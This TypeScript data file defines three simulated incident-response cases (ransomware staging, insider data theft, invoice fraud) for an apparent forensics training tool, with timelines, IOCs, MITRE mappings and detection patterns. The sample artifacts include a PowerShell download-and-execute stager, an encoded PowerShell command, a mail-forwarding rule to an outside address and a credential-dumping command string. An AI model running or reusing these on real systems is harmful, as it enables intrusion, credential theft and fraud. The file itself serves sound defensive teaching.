import type { CaseScenarioId, ForensicsCase } from "./types";

const CASE_RANSOMWARE: ForensicsCase = {
  id: "ransomware_prep",
  title: "Ransomware prep & lateral staging",
  tagline: "Dual-extortion staging: persistence, lateral movement, and credential-access indicators.",
  caseId: "DEX-IR-2026-RP01",
  imageSha256: "7d865e959b2466918c9863afca942d0fb89d7c9ac0c99bafc3749504ded97730",
  minTaggedForReport: 3,
  reportIntro:
    "Suspected pre-encryption activity: registry Run key stager, scheduled beaconing task, PsExec-style lateral movement, and LSASS-adjacent memory strings.",
  analystNotesTemplate:
    "Correlate Security 7045 (PSEXESVC) with Prefetch and pipe strings; map WinRM 4624 Type 3 to jump host; document layered persistence (Run + scheduled task).",
  mftTimeline: [
    {
      ts: "2026-04-18 08:50:02",
      path: "C:\\Users\\Public\\Documents\\stage.ps1",
      action: "FILE_CREATE · USN_REASON_FILE_CREATE",
      artifactIds: ["art-run-key"],
    },
    {
      ts: "2026-04-18 09:10:18",
      path: "C:\\ProgramData\\svchelper\\beacon.dll",
      action: "FILE_MODIFY · MFT $STANDARD_INFO altered",
      artifactIds: ["art-scheduled-task"],
    },
    {
      ts: "2026-04-18 09:14:20",
      path: "C:\\Windows\\Prefetch\\PSEXESVC.EXE-ABCDEF12.pf",
      action: "FILE_CREATE",
      artifactIds: ["art-psexec"],
    },
  ],
  yaraRules: [
    { id: "yr-rp-beacon", name: "Sim_BeaconDll", pattern: "InternetOpenUrlA" },
    { id: "yr-rp-psexec", name: "Sim_PsExecPipe", pattern: "PSEXESVC" },
    { id: "yr-rp-mimi", name: "Sim_MimiBanner", pattern: /sekurlsa::logonpasswords/i },
  ],
  volatilityHints: [
    {
      plugin: "windows.pslist.PsList",
      commandExample: "vol.py -f mem.dmp windows.pslist.PsList",
      teachHint: "Baseline running processes; look for orphaned rundll32 without a desktop parent.",
    },
    {
      plugin: "windows.malfind.Malfind",
      commandExample: "vol.py -f mem.dmp windows.malfind.Malfind",
      teachHint: "In a real lab, injected code sections often pair with your simulated LSASS-adjacent strings.",
    },
    {
      plugin: "windows.registry.hivelist",
      commandExample: "vol.py -f mem.dmp windows.registry.hivelist",
      teachHint: "Maps to offline NTUSER.DAT review for Run keys — same story as your hive excerpt.",
    },
  ],
  artifacts: [
    {
      id: "art-run-key",
      title: "Run key persistence",
      kind: "persistence",
      summary:
        "User-level Run key references a suspicious PowerShell downloader staged under Public Documents.",
      iocs: [
        "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\UpdateHelper",
        "C:\\Users\\Public\\Documents\\stage.ps1",
      ],
      mitre: ["T1547.001 — Boot or Logon Autostart Execution: Registry Run Keys"],
    },
    {
      id: "art-scheduled-task",
      title: "Scheduled task for beaconing",
      kind: "persistence",
      summary:
        "A hidden scheduled task runs every 15 minutes and invokes rundll32 with an unusual DLL path.",
      iocs: [
        "\\Microsoft\\Windows\\DiskCleanup\\SilentCleanup\\Maintenance",
        "C:\\ProgramData\\svchelper\\beacon.dll",
      ],
      mitre: ["T1053.005 — Scheduled Task"],
    },
    {
      id: "art-psexec",
      title: "PsExec service artifacts",
      kind: "lateral_movement",
      summary:
        "Remnants of PsExec remote service installation and a named pipe pattern consistent with lateral tool transfer.",
      iocs: ["PSEXESVC.exe", "\\\\127.0.0.1\\PIPE\\PSEXESVC"],
      mitre: ["T1570 — Lateral Tool Transfer", "T1021.002 — SMB/Windows Admin Shares"],
    },
    {
      id: "art-winrm",
      title: "WinRM session from jump host",
      kind: "lateral_movement",
      summary:
        "Security log shows a network logon (Type 3) from an internal jump host followed by WinRM activity.",
      iocs: ["10.20.30.40", "JUMP-ADM.contoso.lab", "EventID 4624 (LogonType 3)"],
      mitre: ["T1021.006 — Windows Remote Management"],
    },
    {
      id: "art-lsass",
      title: "Credential access indicators (memory)",
      kind: "credential_access",
      summary:
        "Strings suggest LSASS-adjacent modules and a known in-memory pattern used by credential dumping tools (simulated).",
      iocs: ["lsass.exe", "sekurlsa::logonpasswords", "dbghelp.dll (unexpected path)"],
      mitre: ["T1003.001 — LSASS Memory"],
    },
  ],
  fileTree: {
    id: "root",
    name: "C:\\",
    type: "dir",
    children: [
      {
        id: "programdata",
        name: "ProgramData",
        type: "dir",
        children: [
          {
            id: "svchelper",
            name: "svchelper",
            type: "dir",
            children: [
              {
                id: "beacon-dll",
                name: "beacon.dll",
                type: "file",
                content:
                  "; MZ header truncated (simulated)\n; Exports: DllRegisterServer, DllInstall\n; Imports: wininet.dll (InternetOpenUrlA)\n; PDB: C:\\build\\beacon\\release\\beacon.pdb\n",
                artifactIds: ["art-scheduled-task"],
              },
              {
                id: "task-xml",
                name: "Maintenance.xml",
                type: "file",
                content: `<?xml version="1.0" encoding="UTF-16"?>\n<Task version="1.2">\n  <Triggers><CalendarTrigger><Repetition><Interval>PT15M</Interval></Repetition></CalendarTrigger></Triggers>\n  <Actions><Exec><Command>rundll32.exe</Command><Arguments>C:\\ProgramData\\svchelper\\beacon.dll,DllInstall</Arguments></Exec></Actions>\n</Task>\n`,
                artifactIds: ["art-scheduled-task"],
              },
            ],
          },
        ],
      },
      {
        id: "users",
        name: "Users",
        type: "dir",
        children: [
          {
            id: "public-docs",
            name: "Public",
            type: "dir",
            children: [
              {
                id: "documents",
                name: "Documents",
                type: "dir",
                children: [
                  {
                    id: "stage-ps1",
                    name: "stage.ps1",
                    type: "file",
                    content: `# Simulated stager\n$u = "http://10.20.30.99/payload.bin"\nIEX (New-Object Net.WebClient).DownloadString($u)\n`,
                    artifactIds: ["art-run-key"],
                  },
                ],
              },
            ],
          },
          {
            id: "jdoe",
            name: "jdoe",
            type: "dir",
            children: [
              {
                id: "ntuser",
                name: "NTUSER.DAT",
                type: "file",
                content:
                  "(Hive excerpt)\n[Run]\n\"UpdateHelper\"=\"powershell.exe -w hidden -f C:\\\\Users\\\\Public\\\\Documents\\\\stage.ps1\"\n",
                artifactIds: ["art-run-key"],
              },
            ],
          },
        ],
      },
      {
        id: "windows",
        name: "Windows",
        type: "dir",
        children: [
          {
            id: "prefetch",
            name: "Prefetch",
            type: "dir",
            children: [
              {
                id: "pf-psexec",
                name: "PSEXESVC.EXE-ABCDEF12.pf",
                type: "file",
                content:
                  "SCCA… Executable: PSEXESVC.EXE\nRun count: 2\nLast run: 2026-04-18 09:14:22\n",
                artifactIds: ["art-psexec"],
              },
            ],
          },
          {
            id: "system32",
            name: "System32",
            type: "dir",
            children: [
              {
                id: "psexesvc",
                name: "PSEXESVC.exe",
                type: "file",
                content: "MZ… Sysinternals — often abused for lateral movement with remote service creation.\n",
                artifactIds: ["art-psexec"],
              },
            ],
          },
        ],
      },
    ],
  },
  memoryHits: [
    {
      offset: "0x1f4a8c20",
      ts: "2026-04-18 09:12:44",
      preview:
        "... contoso\\backup_svc @ CONTOSO-WS01 ... WinRM Client session to JUMP-ADM.contoso.lab ...",
      artifactIds: ["art-winrm"],
    },
    {
      offset: "0x2b901040",
      ts: "2026-04-18 09:13:01",
      preview:
        "... lsass.exe ... dbghelp.dll loaded from C:\\ProgramData\\svchelper\\ ... (simulated)",
      artifactIds: ["art-lsass"],
    },
    {
      offset: "0x33c0ffe0",
      ts: "2026-04-18 09:13:22",
      preview:
        "... mimikatz-style banner (redacted) ... sekurlsa::logonpasswords ... training artifact",
      artifactIds: ["art-lsass"],
    },
    {
      offset: "0x4012aa00",
      ts: "2026-04-18 09:14:25",
      preview: "... \\\\127.0.0.1\\PIPE\\PSEXESVC ... PSEXESVC ...",
      artifactIds: ["art-psexec"],
    },
  ],
  logLines: [
    {
      ts: "2026-04-18 08:55:12",
      source: "Security",
      eventId: "4625",
      message:
        "Failed logon. Account: admin_test  Reason: Unknown user or bad password. Source: 198.51.100.22",
    },
    {
      ts: "2026-04-18 09:12:03",
      source: "Security",
      eventId: "4624",
      message:
        "Successful logon. Account: backup_svc  Type: 3  Workstation: JUMP-ADM  Source: 10.20.30.40",
      artifactIds: ["art-winrm"],
    },
    {
      ts: "2026-04-18 09:12:41",
      source: "Microsoft-Windows-WinRM",
      eventId: "91",
      message: "WSMan CreateShell completed on Win32_Process resource.",
      artifactIds: ["art-winrm"],
    },
    {
      ts: "2026-04-18 09:14:18",
      source: "System",
      eventId: "7045",
      message: "Service installed. Name: PSEXESVC  Path: %SystemRoot%\\PSEXESVC.exe",
      artifactIds: ["art-psexec"],
    },
    {
      ts: "2026-04-18 09:18:02",
      source: "Security",
      eventId: "4698",
      message:
        "Scheduled task created. Name: \\Microsoft\\Windows\\DiskCleanup\\SilentCleanup\\Maintenance  Author: CONTOSO\\jdoe",
      artifactIds: ["art-scheduled-task"],
    },
  ],
};

const CASE_INSIDER: ForensicsCase = {
  id: "insider_threat",
  title: "Insider data staging",
  tagline: "Removable media, sensitive HR exports, and personal cloud sync traces.",
  caseId: "DEX-IR-2026-IN02",
  imageSha256: "a3f0e5c8b2d1490e9f7a6c4d8e1b0f3a2c5d7e9f0a1b2c3d4e5f6789012345ab",
  minTaggedForReport: 3,
  reportIntro:
    "Anomaly around mass access to HR compensation data, USB mount activity, and upload-style sync client strings.",
  analystNotesTemplate:
    "Tie USB mount logs to file creation on Desktop; correlate 4663 object access with archive timestamps; capture cloud sync agent IOCs for exfil hypothesis.",
  mftTimeline: [
    {
      ts: "2026-03-10 07:15:00",
      path: "E:\\HR_salary_Q1.csv",
      action: "FILE_CREATE · removable volume E:",
      artifactIds: ["art-insider-usb"],
    },
    {
      ts: "2026-03-10 07:42:11",
      path: "C:\\Users\\jdoe\\Desktop\\HR_bundle.zip",
      action: "FILE_CREATE",
      artifactIds: ["art-insider-hrzip"],
    },
    {
      ts: "2026-03-10 08:05:33",
      path: "C:\\Users\\jdoe\\AppData\\Local\\Temp\\onedrive_upload.log",
      action: "FILE_MODIFY",
      artifactIds: ["art-insider-cloud"],
    },
  ],
  yaraRules: [
    { id: "yr-in-usb", name: "Sim_USBLog", pattern: "USBSTOR" },
    { id: "yr-in-hr", name: "Sim_HRCsv", pattern: "SSN,Annual_Salary" },
    { id: "yr-in-sync", name: "Sim_OneDriveChunk", pattern: /chunk_upload_token/i },
  ],
  volatilityHints: [
    {
      plugin: "windows.filescan.FileScan",
      commandExample: "vol.py -f mem.dmp windows.filescan.FileScan | findstr /i zip",
      teachHint: "Finds file objects in memory — complements your Desktop archive hit.",
    },
    {
      plugin: "windows.cmdline.CmdLine",
      commandExample: "vol.py -f mem.dmp windows.cmdline.CmdLine",
      teachHint: "Reconstructs process command lines; look for xcopy/robocopy to removable roots.",
    },
  ],
  artifacts: [
    {
      id: "art-insider-usb",
      title: "USB mass-storage staging",
      kind: "collection",
      summary: "Setupapi / USBSTOR entries show a high-capacity removable disk mounted shortly before sensitive file activity.",
      iocs: ["USB\\VID_0781&PID_5581", "E:\\"],
      mitre: ["T1091 — Replication Through Removable Media"],
    },
    {
      id: "art-insider-hrzip",
      title: "HR compensation archive",
      kind: "collection",
      summary: "Password-protected zip on user Desktop containing CSV columns consistent with payroll exports.",
      iocs: ["C:\\Users\\jdoe\\Desktop\\HR_bundle.zip", "HR_salary_Q1.csv"],
      mitre: ["T1005 — Data from Local System"],
    },
    {
      id: "art-insider-cloud",
      title: "Personal cloud sync trace",
      kind: "collection",
      summary: "Sync client log references chunk upload to a consumer OneDrive tenant outside corporate control.",
      iocs: ["chunk_upload_token", "personal.onmicrosoft.com"],
      mitre: ["T1567.002 — Exfiltration to Cloud Storage"],
    },
  ],
  fileTree: {
    id: "root",
    name: "C:\\",
    type: "dir",
    children: [
      {
        id: "users",
        name: "Users",
        type: "dir",
        children: [
          {
            id: "jdoe",
            name: "jdoe",
            type: "dir",
            children: [
              {
                id: "desktop",
                name: "Desktop",
                type: "dir",
                children: [
                  {
                    id: "hrzip",
                    name: "HR_bundle.zip",
                    type: "file",
                    content:
                      "PK… (simulated) Encrypted archive\nContains: HR_salary_Q1.csv\nColumns: SSN,Annual_Salary,Dept\nComment: staged 2026-03-10\n",
                    artifactIds: ["art-insider-hrzip"],
                  },
                ],
              },
              {
                id: "docs",
                name: "Documents",
                type: "dir",
                children: [
                  {
                    id: "readme",
                    name: "readme.txt",
                    type: "file",
                    content: "No suspicious content — noise file for triage practice.\n",
                  },
                ],
              },
              {
                id: "jdoe-appdata",
                name: "AppData\\Local\\Temp",
                type: "dir",
                children: [
                  {
                    id: "odlog",
                    name: "onedrive_upload.log",
                    type: "file",
                    content:
                      "[2026-03-10T08:05:31] chunk_upload_token=eyJhbGciOi...\ndestination=personal.onmicrosoft.com\n",
                    artifactIds: ["art-insider-cloud"],
                  },
                ],
              },
            ],
          },
        ],
      },
      {
        id: "windir",
        name: "Windows",
        type: "dir",
        children: [
          {
            id: "inf",
            name: "INF",
            type: "dir",
            children: [
              {
                id: "setupapi",
                name: "setupapi.dev.log",
                type: "file",
                content:
                  "... USBSTOR\\Disk&Ven_SanDisk&Prod_Ultra...\nDriver installed 2026-03-10 07:14:58\n",
                artifactIds: ["art-insider-usb"],
              },
            ],
          },
        ],
      },
    ],
  },
  memoryHits: [
    {
      offset: "0x10aa0000",
      ts: "2026-03-10 07:43:02",
      preview: "... xcopy /Y \\\\FILESERVER\\HR\\export\\* E:\\backup\\ ...",
      artifactIds: ["art-insider-usb", "art-insider-hrzip"],
    },
    {
      offset: "0x20bb1000",
      ts: "2026-03-10 08:05:40",
      preview: "... explorer.exe ... HR_bundle.zip ... OneDrive.Sync.Engine ...",
      artifactIds: ["art-insider-cloud"],
    },
  ],
  logLines: [
    {
      ts: "2026-03-10 07:14:59",
      source: "Microsoft-Windows-Kernel-PnP",
      eventId: "400",
      message: "Driver loaded for device USB\\VID_0781&PID_5581\\...",
      artifactIds: ["art-insider-usb"],
    },
    {
      ts: "2026-03-10 07:41:55",
      source: "Security",
      eventId: "4663",
      message:
        "Object accessed. Object: C:\\Shares\\HR\\salary_Q1.csv  Account: CONTOSO\\jdoe  Access: WriteData",
      artifactIds: ["art-insider-hrzip"],
    },
    {
      ts: "2026-03-10 08:05:32",
      source: "Microsoft-Windows-Shell-Core",
      eventId: "9707",
      message: "Cloud sync provider activity logged for non-corporate tenant (simulated).",
      artifactIds: ["art-insider-cloud"],
    },
  ],
};

const CASE_BEC: ForensicsCase = {
  id: "bec_invoice",
  title: "BEC / invoice fraud",
  tagline: "Malicious shortcut, mailbox rules, and finance-themed PowerShell staging.",
  caseId: "DEX-IR-2026-BE03",
  imageSha256: "c9e2d1f0a8b74625314059687abcdeff0123456789abcdef0123456789abcd",
  minTaggedForReport: 3,
  reportIntro:
    "User-assisted execution of a weaponized .lnk masquerading as finance, suspicious transport rules, and scripted outbound requests.",
  analystNotesTemplate:
    "Preserve Outlook rule XML; map 4104 script block to Temp payload; timeline first suspicious login vs rule creation.",
  mftTimeline: [
    {
      ts: "2026-02-22 11:02:00",
      path: "C:\\Users\\cfo\\AppData\\Roaming\\Microsoft\\Windows\\Recent\\Invoice_Feb2026.pdf.lnk",
      action: "FILE_CREATE",
      artifactIds: ["art-bec-lnk"],
    },
    {
      ts: "2026-02-22 11:18:22",
      path: "C:\\Users\\cfo\\AppData\\Local\\Microsoft\\Outlook\\Rules\\rules.dat",
      action: "FILE_MODIFY",
      artifactIds: ["art-bec-rule"],
    },
    {
      ts: "2026-02-22 11:25:01",
      path: "C:\\Windows\\Temp\\invoke_wire.ps1",
      action: "FILE_CREATE",
      artifactIds: ["art-bec-wire"],
    },
  ],
  yaraRules: [
    { id: "yr-bec-lnk", name: "Sim_LnkPowershell", pattern: "powershell.exe -enc" },
    { id: "yr-bec-rule", name: "Sim_ForwardRule", pattern: "ForwardTo" },
    { id: "yr-bec-swift", name: "Sim_WireLang", pattern: /SWIFT.*urgent/i },
  ],
  volatilityHints: [
    {
      plugin: "windows.strings.Strings",
      commandExample: "strings64.exe mem.dmp | findstr /i wire",
      teachHint: "Quick win: finance keywords in process heaps often surface before full YARA passes.",
    },
    {
      plugin: "windows.envars.Envars",
      commandExample: "vol.py -f mem.dmp windows.envars.Envars",
      teachHint: "Malware sometimes drops staging paths into user-level environment blobs.",
    },
  ],
  artifacts: [
    {
      id: "art-bec-lnk",
      title: "Malicious invoice shortcut",
      kind: "initial_access",
      summary:
        "Double-extension style .lnk invokes PowerShell with encoded command pulling second-stage from the web.",
      iocs: ["Invoice_Feb2026.pdf.lnk", "powershell.exe -enc"],
      mitre: ["T1204.002 — User Execution: Malicious File"],
    },
    {
      id: "art-bec-rule",
      title: "Stealth forward / inbox rule",
      kind: "persistence",
      summary: "Transport rule forwards CFO correspondence to external actor mailbox while marking as read.",
      iocs: ["ForwardTo: finance_backup_mx@relay.bad", "rules.dat"],
      mitre: ["T1546.008 — Email Account Manipulation"],
    },
    {
      id: "art-bec-wire",
      title: "Wire-fraud staging script",
      kind: "collection",
      summary: "Script enumerates treasury contacts and builds SWIFT-themed lure body for outbound mail.",
      iocs: ["C:\\Windows\\Temp\\invoke_wire.ps1", "api.telegram.org"],
      mitre: ["T1566.002 — Phishing: Spearphishing Link"],
    },
  ],
  fileTree: {
    id: "root",
    name: "C:\\",
    type: "dir",
    children: [
      {
        id: "users",
        name: "Users",
        type: "dir",
        children: [
          {
            id: "cfo",
            name: "cfo",
            type: "dir",
            children: [
              {
                id: "recent",
                name: "AppData\\Roaming\\Microsoft\\Windows\\Recent",
                type: "dir",
                children: [
                  {
                    id: "badlnk",
                    name: "Invoice_Feb2026.pdf.lnk",
                    type: "file",
                    content:
                      "LNK (simulated)\nTarget: powershell.exe\nArgs: -nop -w hidden -enc SQBmAHAAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAuAC4AKQA=\n",
                    artifactIds: ["art-bec-lnk"],
                  },
                ],
              },
              {
                id: "olk",
                name: "AppData\\Local\\Microsoft\\Outlook",
                type: "dir",
                children: [
                  {
                    id: "rulesfrag",
                    name: "rules_fragment.xml",
                    type: "file",
                    content: `<?xml version="1.0"?>\n<rules>\n  <rule name="AutoArchive" enabled="true">\n    <condition>Subject contains Invoice</condition>\n    <action><ForwardTo>finance_backup_mx@relay.bad</ForwardTo></action>\n  </rule>\n</rules>\n`,
                    artifactIds: ["art-bec-rule"],
                  },
                ],
              },
            ],
          },
        ],
      },
      {
        id: "win",
        name: "Windows\\Temp",
        type: "dir",
        children: [
          {
            id: "wireps",
            name: "invoke_wire.ps1",
            type: "file",
            content:
              "# Simulated BEC helper\n$contacts = Import-Csv .\\treasury.csv\n$body = 'URGENT: SWIFT confirmation required'\nInvoke-RestMethod -Uri https://api.telegram.org/botREDACTED/sendMessage ...\n",
            artifactIds: ["art-bec-wire"],
          },
        ],
      },
    ],
  },
  memoryHits: [
    {
      offset: "0x08cc2000",
      ts: "2026-02-22 11:19:10",
      preview: "... outlook.exe ... New-InboxRule -ForwardTo finance_backup_mx@relay.bad ...",
      artifactIds: ["art-bec-rule"],
    },
    {
      offset: "0x18dd3000",
      ts: "2026-02-22 11:26:44",
      preview: "... URGENT: Wire $240,000 to beneficiary ... SWIFT ... CFO signature ...",
      artifactIds: ["art-bec-wire"],
    },
  ],
  logLines: [
    {
      ts: "2026-02-22 11:02:08",
      source: "Security",
      eventId: "4688",
      message: "New process. Parent: explorer.exe  Command: powershell.exe (encoded)  User: CONTOSO\\cfo",
      artifactIds: ["art-bec-lnk"],
    },
    {
      ts: "2026-02-22 11:18:20",
      source: "Microsoft-Windows-PowerShell",
      eventId: "4104",
      message: "Script block logged (creation of transport rule via New-InboxRule).",
      artifactIds: ["art-bec-rule"],
    },
    {
      ts: "2026-02-22 11:25:30",
      source: "Microsoft-Windows-PowerShell",
      eventId: "4104",
      message: "Script block: invoke_wire.ps1 — Invoke-RestMethod to messaging API.",
      artifactIds: ["art-bec-wire"],
    },
  ],
};

const BY_ID: Record<CaseScenarioId, ForensicsCase> = {
  ransomware_prep: CASE_RANSOMWARE,
  insider_threat: CASE_INSIDER,
  bec_invoice: CASE_BEC,
};

export const FORENSICS_CASE_LIST: ForensicsCase[] = [CASE_RANSOMWARE, CASE_INSIDER, CASE_BEC];

export function getForensicsCase(id: CaseScenarioId): ForensicsCase {
  return BY_ID[id];
}

export function artifactById(artifacts: ForensicsCase["artifacts"], id: string) {
  return artifacts.find((a) => a.id === id);
}

export function collectArtifactIdsFromSelection(
  fsSelected: import("./types").FsNode | null,
  memorySelected: import("./types").MemoryHit | null,
  logSelected: import("./types").LogLine | null,
): Set<string> {
  const s = new Set<string>();
  const add = (ids?: string[]) => ids?.forEach((i) => s.add(i));
  if (fsSelected?.artifactIds) add(fsSelected.artifactIds);
  if (memorySelected?.artifactIds) add(memorySelected.artifactIds);
  if (logSelected?.artifactIds) add(logSelected.artifactIds);
  return s;
}

export function allMitreTechniqueIds(artifacts: ForensicsCase["artifacts"]): string[] {
  const set = new Set<string>();
  for (const a of artifacts) {
    for (const m of a.mitre) {
      const id = m.split("—")[0]?.trim() ?? m;
      if (id) set.add(id);
    }
  }
  return [...set];
}
